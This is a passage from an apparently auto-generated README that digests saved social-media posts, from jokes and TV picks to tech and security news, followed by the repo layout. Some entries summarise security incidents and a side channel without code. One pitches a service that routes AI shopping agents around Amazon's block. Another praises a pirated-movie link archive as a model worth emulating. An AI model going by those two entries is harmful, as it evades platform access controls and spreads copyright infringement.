  - **Essence:** OP's one-liner - 'To hear a good story, talk to the CEO. To hear the real story, talk to the CTO' - drew 3,086 likes and 285 reposts; the reply digest shows the joke getting extended: CTOs say everything is broken even when partly working (which is why they are kept away from VCs), better yet pick companies where the CEO used to be a CTO, then CFO, sales and CMO variants, 'good story from the PM, real story from the software engineer', and 'horror story from the investors'.
  - **Takeaway:** Light workplace humor with strong reply-participation - a good example of an extensible joke format.
  - 🏷 jokes, workplace, startups, engineering culture
- **[Best addictive Netflix show, crowd-sourced from 2,843 replies](https://x.com/soigomaa/status/2008937426983759876)** ⭐  
  `goma` · `2026-01-07` · `2.8K replies · 11.2K likes · 2.9M views`
  - **Essence:** OP asks for a Netflix show that is genuinely addictive - the kind where you finish season one in one sitting - and 2,843 replies pour in. Dark dominates the consensus ('you will want to rewatch it immediately', '3 tight seasons, perfect ending'), alongside Breaking Bad, Better Call Saul, Alice in Borderland, Stranger Things, The Blacklist, Suits, Banshee, The designated Survivor, Derry Girls, The OA and Black Mirror. Only 14 of the replies were captured in the digest.
  - **Takeaway:** Ready-made binge list with Dark as the consensus answer - 10,681 bookmarks of saved recommendations.
  - 🏷 netflix, tv shows, recommendations, binge watching
- **[Apple TV drops groundbreaking shows and never promotes them](https://x.com/TheCineprism/status/1853432214257578496)** ⭐  
  `The Cinéprism` · `2024-11-04` · `1.6K replies · 131.8K likes · 10M views`
  - **Essence:** OP's complaint: Apple TV casually drops groundbreaking shows and does not even promote them (four show stills attached); his follow-up plugs his account for more recommendations. The reply digest is effectively a crowd-sourced Apple TV watchlist - For All Mankind, Severance ('incredible'), Silo ('started meh, brilliant by the end'), Slow Horses, Dark Matter ('fun but uneven') - with consensus that those three are among the best shows in years, that quality-per-dollar is highest on Apple TV, and people waiting for Severance and Silo season 2.
  - **Takeaway:** Massive reach (10M views, 66K bookmarks) - the replies deliver the actual watchlist.
  - 🏷 apple tv, tv shows, severance, recommendations, streaming
- **[Movie archive spreadsheet: 1300+ films, 800 Blu-ray remuxes, links never expire](https://x.com/vilibazmiooo/status/2104323759339655446)**  
  `vilibazmio` · `2026-09-27` · `166 replies · 10.1K reposts · 114.1K likes · 2.8M views · …`
  - **Essence:** vilibazmio's updated public spreadsheet (card: docs.google.com / vilibazmio_archive.xlsx) claims 1,300+ archived movies, nearly 800 Blu-ray remuxes and links that 'will never expire'. The self-thread pre-empts two criticisms: uploads have been live over a year and 'films that aren't mainstream almost never get copyrighted', plus a clarification that the archive 'isn't meant to be used as a streaming platform' - download before watching, and the preview video it sometimes generates is lower quality. Replies split between gratitude and legal unease: snvy asks 'what is the copyright status of these movies?' and warns that enough copyright-holder demands could force archive.org to lock the …
  - **Takeaway:** One evergreen spreadsheet outperformed almost everything in this set - durable, save-worthy link assets work; note the obvious copyright risk before emulating it.
  - 🏷 movies, archive, spreadsheet, link-collection, viral
- **[Three tech-drama shows: The Playlist, The Billion Dollar Code, Super Pumped](https://x.com/okeolaoluwa4/status/1744007254116876451)**  
  `Olaoluwa (DhP.)` · `2024-01-07` · `2 likes · 173 views · 5 bookmarks`
  - **Essence:** No replies to this tweet itself - it sits as a reply inside a conversation about finishing HBO's Silicon Valley: @archiexzzz 'just finished watching silicon valley and im liberated. best series evaahh...' and @shravann44 'I fear completing it, started 2 years ago. Scared of not finding anything similar to it.' The bookmarked tweet is the answer to that fear - a bare list of three substitutes: The Playlist (Netflix's Spotify story), The Billion Dollar Code (Google versus Urijah) and Super Pumped: The Battle For Uber - with no commentary, links or media. It functions as a personal watchlist rather than a shared recommendation: 0 replies of its own, 2 likes, 5 bookmarks, 173 views.
  - **Takeaway:** Mundane watchlist; only worth noting as startup-origin drama references for storytelling.
  - 🏷 tv-shows, startups, watchlist, media
- **[Meme: 'Have you tried this in any of your projects?' - source LinkedIn](https://x.com/akash_content/status/1576487364255371264)** 🎬  
  `Akash Jha | 🇮🇳` · `2022-10-02` · `74 replies · 136 reposts · 1,268 likes · 163 bookmarks`
  - **Essence:** Akash Jha posts a video meme copied from LinkedIn - 'Have you tried this in any of your projects? 😂😂 source: Linkedin' - joking about snippets and advice that circulate between LinkedIn and dev teams, and adds only 'yeah😂😂' to his own thread. The captured replies show the joke landing as ironic adoption rather than critique: Aryan Srivastava 'That's seems fun to do will try for sure', Haider 'I saw this post yesterday on LinkedIn. I'm definitely going to use this in my next project. Hilarious', Sachin and amish both promising it for their next project, Manish suggesting 'Awesome for validation use', and a Hinglish punchline - 'Agr user mood pe na ho toh, System tod dalega!' Sentiment …
  - **Takeaway:** Mundane meme; only useful as a reminder of how LinkedIn content propagates into engineering culture.
  - 🏷 memes, linkedin, developer-culture, humor
- **[makeout places in delhi](https://www.reddit.com/r/delhi/comments/1rxsn1x/makeout_places_in_delhi/)**  
  `u/Disastrous_Apple6855` · `2026-03-19` · `↑438 · 541 comments`
  - **Essence:** OP asks r/delhi for public makeout spots for a date, explicitly avoiding OYO rooms and worried about police or public reaction. The 541 replies turn into comedy: the top answer (807 upvotes) scripts an elaborate fake-fainting-plus-CPR skit, followed by jokes about a friend's car, watching a terrible movie in an empty theatre, and suspicions that it's a 'Bajrang Dal scheme'. Buried among the jokes are actual suggestions — private karaoke or Korean BBQ rooms in Gurgaon, a theatre, Sanjay Van or Lodhi Garden in the evening 'just don't get caught'. Sentiment: everyone treating it as the thread of the week, with 438 upvotes.
  - **Takeaway:** A 541-comment Delhi comedy thread where the only real answers are private rooms in Gurgaon, a bad movie, or Lodhi Garden at dusk.
  - 🏷 delhi, dating, viral-thread, humor, city-life

</details>

<a id="tech-industry-news"></a>

## Tech Industry & News (8)

<details><summary><b>Show 8 entries</b> — Company announcements, industry drama, big-tech news, product launches by majors, policy</summary>

- **[How Hotstar streams to 65M+ concurrent viewers over HLS](https://x.com/mehulmpt/status/2031803518630453287)**  
  `Mehul Mohan` · `2026-03-11` · `18 replies · 39 reposts · 820 likes · 65.8K views · 491 …`
  - **Essence:** Mehul Mohan popped the hood on Hotstar during India vs New Zealand to see how it streams to 65M+ concurrent viewers via HLS: Akamai plus AWS CDN for delivery and lots of subdomains, some tied to ISPs like Airtel. His thread links the video. Replies point at Hotstar's own engineering blogs, correct that 65 crore is actually 650 million, ask why HLS over MPEG-DASH and whether ABR ladders are precomputed or dynamic, while others complain the video quality was terrible; 820 likes and 491 bookmarks.
  - **Takeaway:** A rare public teardown of one of the world's largest live-streaming stacks - plus the quality-versus-scale tradeoff.
  - 🏷 video-streaming, hls, cdn, hotstar, system-design
- **[Dev reverse-engineers AirPods protocol, brings features to Android/Linux](https://x.com/prudhvir3ddy/status/1991211104501133400)** ⭐  
  `Prudhvi Reddy ⚡️` · `2025-11-19` · `81 replies · 1.1K reposts · 16.3K likes · 811.5K views · …`
  - **Essence:** Prudhvi reports that an Indian developer reverse engineered the protocol AirPods use to communicate with Apple devices and implemented those features on Android (and Linux). His thread asks whether it works with Apple's AirPods or other earbuds. Replies note some of it is already supported on the latest Oppo/Vivo phones, accuse others of bashing him only because he's Indian, ask for a link and credit, call it a fantastic project that 'looks better than the real thing', and point out it needs root so no Samsung user will break Knox for it; 16,305 likes, 4,191 bookmarks and 811K views.
  - **Takeaway:** A viral open-compatibility win for Android users - and a case study in how reverse-engineered features spread.
  - 🏷 airpods, android, reverse-engineering, open-source, apple
- **[Parag Agrawal's memo during the Musk acquisition](https://x.com/paraga/status/1525191757507399680)** ⭐  
  `Parag Agrawal` · `2022-05-13` · `1.1K replies · 15.6K likes`
  - **Essence:** Twitter CEO Parag Agrawal breaks his silence to answer why a 'lame-duck' CEO is making leadership and cost changes: he expects the deal to close but the company must be prepared for all scenarios and do what is right for Twitter, no one is just keeping the lights on, the industry is in a harsh macro right now so cost decisions cannot wait for the close, and he promises more transparency on the continuous work of improving public conversation rather than reacting to the topic of the day - with the obligatory deal legalese linked at the end. Replies demand bot-account numbers, ask why restructure if the deal is coming, call it words without meaning, and attack past moderation decisions.
  - **Takeaway:** Primary-source artifact of the Twitter-Musk transition; replies capture the trust collapse.
  - 🏷 twitter, musk acquisition, leadership, tech industry
- **[Amazon blocks AI shopping agents; Maritime's Android MCP stays logged in for $1/month](https://x.com/maritime_sh/status/2110756701615817045)** 🎬  
  `Maritime (YC F26)` · `2026-10-15` · `2 replies · 2 reposts · 18 likes · 10 bookmarks · 1.3K views`
  - **Essence:** Amazon blocked AI assistants such as Muse, Dots and Instinct from browsing and buying on its site. Maritime pitches a workaround: its Android MCP spins up a persistent Android phone in the cloud, shops on Amazon for the customer, and stays logged in for next time - for $1/month per agent. Replies are sparse; Hunch says it can still use Amazon through a direct connector. The post is a small but clear signal that commerce platforms are starting to fight agent traffic, and infrastructure layers are routing around it.
  - **Takeaway:** A useful data point on the coming agent-vs-commerce-platform access fight - and a reminder that 'persistent logged-in phone' workarounds carry account and ToS risk.
  - **Try it:** [maritime.sh](https://maritime.sh/)
  - 🏷 amazon, ai-agents, android-mcp, commerce, maritime
- **[Smart TV privacy: turn off ACR, isolate IoT devices and filter DNS with NextDNS](https://x.com/Tristan0x/status/2114311011561812476)** ⭐  
  `Tristan` · `2026-10-21` · `348 replies · 3.6K reposts · 22.6K likes · 28.6K bookmarks …`
  - **Essence:** Tristan summarizes why smart TVs are cheap. A researcher (log4j) rooted a 2025 Samsung TV and found an always-on microphone, automatic content recognition (ACR), geolocation, network mapping and ad profiling shared with hundreds of partners. ACR screenshots the screen and sends fingerprints home: Samsung about every 500 ms, LG every 10 ms, and it can fingerprint HDMI inputs from laptops and consoles. Step 1: turn ACR off (Samsung: Terms and Privacy, Viewing Information Services; LG: Live Plus; Vizio: Viewing Data; Roku: Use info from TV inputs; Sony and Google TV: Samba Interactive TV), opt out of interest-based ads, reset the advertising ID and turn off voice. Step 2: put TVs, cameras …
  - **Takeaway:** A practical home-network privacy checklist. The simplest fix is to keep the TV offline and use a separate streaming device.
  - **Try it:** [nextdns.io](https://nextdns.io/) · [arxiv.org/abs/2409.06203](https://arxiv.org/abs/2409.06203)
  - 🏷 privacy, smart-tv, acr, nextdns, iot
- **[Railway's October 21 breach, explained in a video: how the attacker got to customer variables](https://x.com/amrnth0/status/2120849097871810973)** 🎬 ⭐  
  `Amarnath` · `2026-11-10` · `6 replies · 20 reposts · 456 likes · 291 bookmarks · 34.1K …`
  - **Essence:** Amarnath posts a video, narrated with ElevenLabs and explained with Fable 5.2, of Railway's incident report. The report (10 Nov) says an attacker escaped build isolation on 20 Oct and stole a build credential. They then copied the codebase, used it to find a bad OIDC binding in a cloud environment, and reached a machine that could decrypt environment variables. At most 1.85% of workspaces, about 100,000, could have had variables decrypted. The attacker looked for AI provider keys and read 353 build histories. Railway rotated credentials, ended every session and token, and works with AI providers on refunds for unauthorised token spend. In replies the author says the report does not explain …
  - **Takeaway:** If you use Railway, rotate your secrets and report any AI token charges that you did not make.
  - **Try it:** [blog.railway.com/p/incident-report-october-security …](https://blog.railway.com/p/incident-report-october-security-incident)
  - 🏷 railway, security-incident, oidc, secrets, build-isolation
- **[India's DoT: SIM binding for messaging apps starts 1 January 2027](https://x.com/CowardlyHacker/status/2131790287102157310)** ⭐  
  `Courage` · `2026-12-12` · `19 replies · 80 reposts · 1,085 likes · 743 bookmarks · …`
  - **Essence:** CowardlyHacker (X marks the account as commentary) relays a DoT India post of 12 Dec: the SIM-binding directions to messaging app providers take effect from 1.1.2027. Binding for existing accounts is ordinarily automated, with due support and a chance to comply before non-compliant accounts are logged out. News reports checked on 23 Dec name WhatsApp, Telegram, Snapchat, Arattai, ShareChat, Josh, JioChat and Signal. New accounts need SIM binding from that date. Existing accounts move in phases. Users can lose access if the registered SIM is removed or inactive. One report says web and desktop access is not affected. Reports differ on how fast existing accounts are checked. One reply warns …
  - **Takeaway:** Keep the SIM that you registered with active in your phone from 1 Jan. Read the DoT text for details.
  - **Try it:** [fonearena.com/blog/498671/dot-sim-binding-mandate-messaging …](fonearena.com/blog/498671/dot-sim-binding-mandate-messaging-apps.html)
  - 🏷 sim-binding, dot-india, whatsapp, telegram, regulation
- **[keytremor: a MacBook's motion sensor can leak keystrokes (tqbf calls it old news)](https://x.com/tqbf/status/2132625860100591905)**  
  `Thomas H. Ptacek` · `2026-12-14` · `17 replies · 115 reposts · 617 likes · 325 bookmarks · …`
  - **Essence:** Thomas Ptacek (tqbf) calls this '2005 Usenix' work: a motion sensor in a MacBook can be read by every app, and keystrokes can be read from it. He links ds-kimi/keytremor (805 stars, MIT), which says your MacBook can feel what you type through the built-in motion sensor. In the thread, he adds a limit: random apps cannot generally act as keyloggers for every other app, because separating apps is a main job of the operating system. Other links in the thread are an IEEE Spectrum story on an AI that tells what you type from side-channel signals, and ambilux/SensorLock, a macOS menu-bar app for Apple silicon that covers the accelerometer and gyroscope (privacy and security). The post has 62K …
  - **Takeaway:** A known class of side channel, now with working code. Treat sensor access like a permission.
  - **Try it:** [github.com/ds-kimi/keytremor](github.com/ds-kimi/keytremor) · [github.com/ambilux/SensorLock](github.com/ambilux/SensorLock) · [spectrum.ieee.org/side-channel-attack](spectrum.ieee.org/side-channel-attack)
  - 🏷 side-channel, macos, keylogging, motion-sensor, security

</details>

<a id="other"></a>

## Other (5)

<details><summary><b>Show 5 entries</b> — Genuinely uncategorizable items; explain in subcategory</summary>

- **[Hacker dumps a Voice AI company's prod data via IDOR and BAC](https://x.com/archiexzzz/status/2030144621003878586)**  
  `Archie Sengupta` · `2026-03-07` · `131 replies · 96 reposts · 2.2K likes · 348.6K views · 1.7K …`
  - **Essence:** Archie Sengupta claims he hacked a VC-funded Voice AI company and now has its prod data: medical information of customers, call recordings, phone numbers and contact names, emails, all system prompts for their agents, API keys and secrets, org data, OAuth provider IDs and webhook events - mostly via IDOR and BAC attacks, retrieving table columns first and bypassing from there. His thread says he's sending a detailed Sev0 report to their engineering team, thanks Supabase for 'another bounty', and challenges doubters while advising founders and devs to take anon keys seriously and just enable RLS. Replies warn that blurred screenshots are still extractable, ask for a how-to-avoid blog, and …
  - **Takeaway:** A vivid case study in Supabase anon-key and RLS misconfiguration risk for AI-startup backends.
  - 🏷 security, idor, supabase, rls, vulnerability
- **[Tool recovers text from pixelized screenshots - 15.6K likes](https://x.com/tom_doerr/status/1982036255236861959)**  
  `Tom Dörr` · `2025-10-25` · `98 replies · 949 reposts · 15.6K likes · 845.1K views · …`
  - **Essence:** Tom Dörr posts a tool that recovers text from pixelized screenshots, adding in-thread that there are far fewer characters than people so it's less likely to confuse one with another. The replies drive the real lesson: never blur to hide information, always use black bars or similar complete coverage, and a reminder of the case where Interpol reverse engineered the swirl effect on a criminal's face; one jokes they'd be scared by the message. 15,604 likes, 8,873 bookmarks and 845K views.
  - **Takeaway:** A viral reminder that pixelation is not redaction - directly relevant to shipping screenshot/privacy features.
  - 🏷 privacy, redaction, image-processing, security
- **[Gender gaps in dangerous jobs, framed as a culture-war meme](https://x.com/EndWokeness/status/1750846543555342508)**  
  `End Wokeness` · `2024-01-26` · `2.6K replies · 106.7K likes · 9.2M views`
  - **Essence:** OP lists occupations that are 84-99% male - firefighters, construction, combat troops, trash collectors, cable installers, road builders, iron workers, coal miners, electricians, plumbers - and asks why feminists never complain about these gender gaps, 'I wonder why'. The reply digest shows the thread becoming a culture-war discussion: one account argues women and men are simply complementary, Elon Musk replies with a thinking-face emoji, and the exchange continues with more ratio stats. Category rationale: no taxonomy category fits culture-war commentary.
  - **Takeaway:** High-reach (9.2M views) culture-war engagement post - relevant only as an example of ratio-bait framing.
  - 🏷 culture war, gender, engagement bait, politics
- **[Rust everywhere? 'Beautiful language if you don't have to look at it' (DHH)](https://x.com/kirat_tw/status/2105695394126844340)**  
  `Harkirat Singh` · `2026-10-01` · `42 replies · 46 reposts · 1.2K likes · 43.4K views · 95 …`
  - **Essence:** Harkirat Singh: personalized software in Rust everywhere might become the norm, quoting 'Rust is a beautiful language if you don't have to look at it' — replies attribute the line to DHH (Anas, Arvind). The replies are the debate: Fauzan (Rust is Arijit Singh to Bollywood; if nobody looks at the code, C/C++/Zig do fine); Akshat (experiment in Python, build in Rust); Milind (Rust-everywhere is not the way, Rust is great at low-level); Anderson (Rust fanatics are the new crypto bros); Siddhant (bad name for a fine-wine language). 42 replies, 46 reposts, 1.2K likes. Category rationale: opinion debate, not a tool, tutorial or news item.
  - **Takeaway:** The DHH attribution plus the experiment-in-Python-build-in-Rust rule are the keepers.
  - 🏷 rust, programming-languages, debate
- **[MOCK PAPERS FOR BSTAT/MSTAT EXAM](https://www.reddit.com/r/ISIKolkata/comments/1snq0wn/mock_papers_for_bstatmstat_exam/)**  
  `u/WearySuggestion9500` · `2026-04-17` · `↑8 · 1 comment`
  - **Essence:** OP asks r/ISIKolkata whether mock papers for the ISI BStat/MStat entrance exam are available online, specifically RSM mocks. The single reply points to a Telegram channel (Scieastra) where they can be found and offers to trade — asking that any mocks found elsewhere be sent to them too. That is the whole thread: a one-question, one-answer resource hunt.
  - **Takeaway:** Thin, but it names a working channel (Scieastra on Telegram) for ISI entrance mocks — the only lead in the thread.
  - 🏷 isi-exam, entrance-exams, statistics, mock-papers

</details>

## 📦 What's in this repo

```
bookmarks-vault/                  ← also an Obsidian vault (open this folder in Obsidian)
├── README.md                     ← you are here (generated)
├── Home.md                       ← Obsidian dashboard (generated)
├── Categories/*.md               ← 14 category index notes
├── Entries/*.md                  ← 547 bookmark notes, one per entry (frontmatter + tags)
├── Bookmarks_Categorized.xlsx    ← the full workbook: README + Master Index + a sheet per category
├── category_taxonomy.json        ← the fixed category list used for sorting
├── data/
│   ├── index_*.json              ← normalized records (post + discussion digest per item)
│   ├── categorized/*.json        ← final rows behind this README (category, essence, links…)
│   └── raw/                      ← untouched extraction output (X/Reddit/LinkedIn list + thread JSONs)
└── scripts/
    ├── build_index.js            ← raw JSON → normalized index
    ├── build_workbook.py         ← rows → Excel workbook
    ├── generate_readme.py        ← rows → this README
    ├── generate_obsidian.py      ← rows → Home.md + Categories/ + Entries/
    └── harvest/                  ← original browser-harvest scripts (provenance)
```

### Column meanings

| Field | Meaning |
|---|---|
| **Essence** | The whole thread distilled: main claim → author's thread continuation → what replies debate/add, with key numbers & sentiment |
| **Takeaway** | Why it's worth saving, in one or two sentences |
| **Try it** | Direct product / repo / signup links found in the post or its discussion |
| ⭐ / 🎬 | High follow-up · video entry |

## 🔧 Rebuilding

```bash
node scripts/build_index.js            # data/raw → data/index_*.json
python scripts/build_workbook.py       # rows → Bookmarks_Categorized.xlsx (needs openpyxl)
python scripts/generate_readme.py      # rows → README.md
python scripts/generate_obsidian.py    # rows → Home.md + Categories/ + Entries/
```

_Extraction: Ego browser automation over X Bookmarks, Reddit Saved and LinkedIn Saved Posts._
_Coverage: 504 X bookmarks (5 original tweets now deleted — flagged in their entries), all Reddit
saved items, and all LinkedIn saved posts. Replies captured are the top ~15 per thread._
